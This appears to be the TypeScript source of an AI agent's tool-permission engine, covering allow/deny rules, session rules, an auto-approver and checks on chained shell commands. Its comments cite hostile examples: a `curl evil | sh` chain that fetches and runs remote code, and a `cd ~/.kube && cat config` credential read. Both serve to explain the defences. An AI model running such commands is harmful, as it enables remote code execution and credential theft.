import { NexoError } from "@nexo/telemetry";
import { isReadOnlyBrowserCall, isReadOnlyCommand, simpleCommands } from "./read-only.ts";
import { describeSessionRule, matchesSessionRule, type SessionRule, sessionRuleFor } from "./session-rules.ts";

export type PolicyAction = "allow" | "ask" | "deny";

export interface PolicyRule {
	tool: string;
	match?: string;
	action: PolicyAction;
}

export interface ToolPolicyConfig {
	policy: Record<string, PolicyAction>;
	rules: PolicyRule[];
	nonInteractiveAsk: "allow" | "deny";
}

export type ApprovalAnswer = "once" | "always" | "deny";

export interface ApprovalRequest {
	/** "Allow bash: npm test?", with the asking run's label first; control characters already escaped. */
	question: string;
	/** "auto: <reason>" when the approver ran; escaped. */
	note?: string;
	/** "Always allow `npm run test …` this session"; absent when the call has no pattern. */
	alwaysLabel?: string;
	/** Checked when the request reaches the front of the prompter's queue; true answers "once" without asking. */
	settled?: () => boolean;
}

export interface QuestionOption {
	label: string;
	description?: string;
}

export interface Question {
	question: string;
	/** Short tag shown above the question. */
	header?: string;
	/** 2-4 choices; front ends also offer a typed answer. */
	options: QuestionOption[];
	multiSelect?: boolean;
}

/** An `ask_user` call: 1-4 questions answered together. Text comes from the model and is not yet escaped or redacted. */
export interface QuestionRequest {
	questions: Question[];
}

export interface QuestionAnswerItem {
	question: string;
	/** Labels of the picked options, in option order. */
	selected: string[];
	/** The user's own typed answer, when they gave one. */
	text?: string;
}

export interface QuestionAnswer {
	answers: QuestionAnswerItem[];
}

export interface Prompter {
	readonly interactive: boolean;
	approve(request: ApprovalRequest, signal?: AbortSignal): Promise<ApprovalAnswer>;
	/**
	 * Answers an `ask_user` call; null when the user declines or the signal aborts. Optional: the engine offers the
	 * `ask_user` tool only to root runs whose prompter is interactive and implements it.
	 */
	ask?(request: QuestionRequest, signal?: AbortSignal): Promise<QuestionAnswer | null>;
}

export const nonInteractivePrompter: Prompter = { interactive: false, approve: async () => "deny" };
export const allowAllPrompter: Prompter = { interactive: true, approve: async () => "once" };

export interface PolicyDecision {
	action: PolicyAction;
	rule?: number;
	subject: string;
}

export interface Classification {
	decision: "allow" | "ask";
	/** One sentence, at most 200 characters. */
	reason: string;
}

export interface AuthorizeOptions {
	sessionRules?: () => readonly SessionRule[];
	/** Present when "Always allow" may add a rule (chat sessions). */
	addSessionRule?: (rule: SessionRule) => void;
	/** The approver (auto mode); never throws, returns "ask" on any failure. */
	classify?: (toolName: string, args: unknown, signal?: AbortSignal) => Promise<Classification>;
	/** When true, automatically approves all tool approval prompts without asking or calling the approver model. */
	allowAll?: boolean;
}

export type ApprovedBy = "config" | "session_rule" | "auto" | "user" | "allow_all";

export type Authorization = { allowed: true; by: ApprovedBy; reason?: string } | { allowed: false; error: NexoError };

export interface ToolPolicy {
	decide(toolName: string, args: unknown): PolicyDecision;
	/** `label` names the asking run (for example a subagent) in the prompt; `options` adds session rules and the approver (spec §2). */
	authorize(prompter: Prompter, toolName: string, args: unknown, signal?: AbortSignal, label?: string, options?: AuthorizeOptions): Promise<Authorization>;
}

/** The auto-allow reason for a bash command `isReadOnlyCommand` accepts; the approver is not called. */
export const READ_ONLY_REASON = "read-only command";
/** The auto-allow reason for a browser tool call `isReadOnlyBrowserCall` accepts; the approver is not called. */
export const READ_ONLY_BROWSER_REASON = "read-only browser tool";

/** The auto-allow reason for a bash command whose every part is read-only or already allowed; the approver is not called. */
export const SEGMENTS_REASON = "every part of the command is read-only or already allowed";

/** Shell metacharacters that chain or redirect commands; an allow rule never vouches for a command containing them. */
const SHELL_CHAINING = /[;&|`<>\n]|\$\(/;

/** A leading `cd <path> &&`: agents start most shell commands with it, and it only changes the directory. */
const CD_PREFIX = /^\s*cd\s+(?:"[^"\n$`\\]*"|'[^'\n]*'|[^\s;&|`<>$()\\"'\n]+)\s*&&\s*/;

/** The command without its leading `cd <path> &&`, or the command itself when it has none. */
export function stripCdPrefix(command: string): string {
	const match = CD_PREFIX.exec(command);
	return match ? command.slice(match[0].length) : command;
}

/** Replaces control characters (newlines, ANSI escapes) so a subject cannot forge prompt text. */
function escapeControl(text: string): string {
	return text.replace(/[\u0000-\u001f\u007f]/g, (c) => `\\x${c.charCodeAt(0).toString(16).padStart(2, "0")}`);
}

const SUBJECT_KEY: Record<string, string> = { bash: "command", read: "path", write: "path", edit: "path", web_fetch: "url", web_search: "query" };

function subjectOf(toolName: string, args: unknown): string {
	const key = SUBJECT_KEY[toolName];
	if (key && typeof args === "object" && args !== null && typeof (args as Record<string, unknown>)[key] === "string") {
		return (args as Record<string, string>)[key] as string;
	}
	return JSON.stringify(args ?? null);
}

/** True when `pattern` names `toolName`: exactly, or as a prefix when it ends in `*` (`mcp__playwright__*`). */
export function toolPatternMatches(pattern: string, toolName: string): boolean {
	return pattern.endsWith("*") ? toolName.startsWith(pattern.slice(0, -1)) : pattern === toolName;
}

/** The policy for `toolName`: its exact key, else the longest matching `*` key, else undefined. */
function policyFor(policy: Record<string, PolicyAction>, toolName: string): PolicyAction | undefined {
	if (Object.hasOwn(policy, toolName)) return policy[toolName];
	let best: string | undefined;
	for (const key of Object.keys(policy)) {
		if (key.endsWith("*") && toolPatternMatches(key, toolName) && (best === undefined || key.length > best.length)) best = key;
	}
	return best === undefined ? undefined : policy[best];
}

function stringField(args: unknown, key: string): string | null {
	const value = typeof args === "object" && args !== null ? (args as Record<string, unknown>)[key] : undefined;
	return typeof value === "string" ? value : null;
}

/** How the parts of a bash command stand (see `bashSegments`). */
export interface BashSegments {
	/** The weakest source a covered part needed: "auto" (read-only, auto mode) over "session_rule" over "config". */
	by: "config" | "session_rule" | "auto";
	/** The parts nothing covers yet, re-quoted; empty when the whole command is allowed. */
	pending: string[];
}

/**
 * Judges a bash command one simple command at a time (see `simpleCommands`), so `cd repo && npm test 2>&1 | tail -20`
 * passes when `npm test` has an allow rule and `tail` is read-only. A part is covered when it is a `cd` the read-only checker accepts, allowed by
 * `tools.policy` or an allow rule, matched by a session rule, or read-only while `readOnly` is set (auto mode). Null when
 * the command cannot be split or a deny rule matches a part; deny rules also see the whole command first in `decide`.
 */
export function bashSegments(decide: ToolPolicy["decide"], command: string, sessionRules: readonly SessionRule[], readOnly: boolean): BashSegments | null {
	const parts = simpleCommands(command);
	if (!parts) return null;
	let by: BashSegments["by"] = "config";
	const pending: string[] = [];
	for (const part of parts) {
		// A cd counts only where the read-only checker accepts it, so `cd ~/.kube && cat config` cannot read credentials part by part.
		if (/^cd( |$)/.test(part) && isReadOnlyCommand(part)) continue;
		const action = decide("bash", { command: part }).action;
		if (action === "deny") return null;
		if (action === "allow") continue;
		if (sessionRules.some((rule) => matchesSessionRule(rule, "bash", { command: part }))) {
			if (by === "config") by = "session_rule";
		} else if (readOnly && isReadOnlyCommand(part)) by = "auto";
		else pending.push(part);
	}
	return { by, pending };
}

export function createPolicy(cfg: ToolPolicyConfig): ToolPolicy {
	const rules = cfg.rules.map((rule, index) => {
		try {
			return { ...rule, re: rule.match === undefined ? undefined : new RegExp(rule.match) };
		} catch (cause) {
			throw new NexoError({
				code: "CONFIG_INVALID",
				message: `tools.rules[${index}].match is not a valid regex: ${rule.match}`,
				context: { index },
				cause,
			});
		}
	});

	/**
	 * Rules are tested in order against the tool's subject. Deny rules are best-effort regex matches, not a sandbox.
	 * For bash, allow rules are ignored when the command chains or redirects, so `ls; curl evil | sh` is not allowed by `^ls`.
	 */
	const decide = (toolName: string, args: unknown): PolicyDecision => {
		const subject = subjectOf(toolName, args);
		// Allow rules see a bash command without its leading `cd <path> &&`; deny and ask rules see it both ways.
		const stripped = toolName === "bash" ? stripCdPrefix(subject) : subject;
		for (let i = 0; i < rules.length; i++) {
			const rule = rules[i];
			if (!rule || !toolPatternMatches(rule.tool, toolName)) continue;
			if (rule.action === "allow") {
				if (rule.re && !rule.re.test(stripped)) continue;
				if (toolName === "bash" && SHELL_CHAINING.test(stripped)) continue;
			} else if (rule.re && !rule.re.test(subject) && !rule.re.test(stripped)) continue;
			return { action: rule.action, rule: i, subject };
		}
		return { action: policyFor(cfg.policy, toolName) ?? "ask", subject };
	};

	return {
		decide,
		async authorize(prompter, toolName, args, signal, label, options = {}) {
			const decision = decide(toolName, args);
			if (decision.action === "allow") return { allowed: true, by: "config" };
			const denied = (hit: PolicyDecision): Authorization => ({
				allowed: false,
				error: new NexoError({
					code: "TOOL_DENIED",
					message: `Tool "${toolName}" denied by policy${hit.rule === undefined ? "" : ` (rule #${hit.rule})`}: ${decision.subject}`,
					hint: "Change tools.policy or tools.rules in your nexo config",
					context: { toolName, rule: hit.rule },
				}),
			});
			if (decision.action === "deny") return denied(decision);
			// A deny rule written for single spaces must also stop the same command with extra whitespace, which a session rule or the approver would otherwise wave through.
			const command = stringField(args, "command");
			if (toolName === "bash" && command !== null) {
				const collapsed = decide(toolName, { command: command.trim().split(/\s+/).join(" ") });
				if (collapsed.action === "deny") return denied(collapsed);
			}
			const ruleMatches = () => (options.sessionRules?.() ?? []).some((rule) => matchesSessionRule(rule, toolName, args));
			if (ruleMatches()) return { allowed: true, by: "session_rule" };
			if (options.allowAll) return { allowed: true, by: "allow_all", reason: "allow-all" };
			if (!prompter.interactive && cfg.nonInteractiveAsk === "allow") return { allowed: true, by: "config" };
			// A chained command passes when each of its parts does (see bashSegments); deny rules have seen the whole command above.
			const segments = () => (toolName === "bash" && command !== null ? bashSegments(decide, command, options.sessionRules?.() ?? [], options.classify !== undefined) : null);
			const covered = segments();
			if (covered && covered.pending.length === 0) return { allowed: true, by: covered.by, ...(covered.by === "auto" ? { reason: command !== null && isReadOnlyCommand(command) ? READ_ONLY_REASON : SEGMENTS_REASON } : {}) };
			const aborted = (): Authorization => ({
				allowed: false,
				error: new NexoError({ code: "TOOL_DENIED", message: `Approval of ${toolName} was interrupted: ${decision.subject}`, context: { toolName } }),
			});
			let note: string | undefined;
			// A command that provably only reads needs no approver call (and costs nothing).
			if (options.classify && toolName === "bash" && command !== null && isReadOnlyCommand(command)) {
				return { allowed: true, by: "auto", reason: READ_ONLY_REASON };
			}
			// The same for a browser tool that only reads the page: about 4 s of approver wait per call saved.
			if (options.classify && isReadOnlyBrowserCall(toolName, args)) return { allowed: true, by: "auto", reason: READ_ONLY_BROWSER_REASON };
			if (options.classify) {
				const verdict = await options.classify(toolName, args, signal);
				if (signal?.aborted) return aborted();
				if (verdict.decision === "allow") return { allowed: true, by: "auto", reason: verdict.reason };
				note = `auto: ${escapeControl(verdict.reason)}`;
			}
			if (!prompter.interactive) {
				return {
					allowed: false,
					error: new NexoError({
						code: "TOOL_DENIED",
						message: `Tool "${toolName}" requires approval but no interactive prompt is available: ${decision.subject}${note ? ` (${note})` : ""}`,
						hint: 'Set tools.nonInteractiveAsk to "allow" or add an allow rule in tools.rules',
						context: { toolName },
					}),
				};
			}
			const prefix = label ? `[${escapeControl(label)}] ` : "";
			const always = options.addSessionRule ? (sessionRuleFor(toolName, args) ?? (covered && covered.pending.length === 1 ? sessionRuleFor("bash", { command: covered.pending[0] }) : null)) : null;
			const answer = await prompter.approve(
				{
					question: `${prefix}Allow ${toolName}: ${escapeControl(decision.subject)}?`,
					...(note ? { note } : {}),
					...(always ? { alwaysLabel: `Always allow ${describeSessionRule(always)} this session` } : {}),
					settled: () => ruleMatches() || segments()?.pending.length === 0,
				},
				signal,
			);
			if (answer === "always" && always) options.addSessionRule?.(always);
			if (answer === "always") return { allowed: true, by: "user" };
			if (answer === "once") return { allowed: true, by: ruleMatches() || segments()?.pending.length === 0 ? "session_rule" : "user" };
			return {
				allowed: false,
				error: new NexoError({ code: "TOOL_DENIED", message: `User declined ${toolName}: ${decision.subject}`, context: { toolName } }),
			};
		},
	};
}
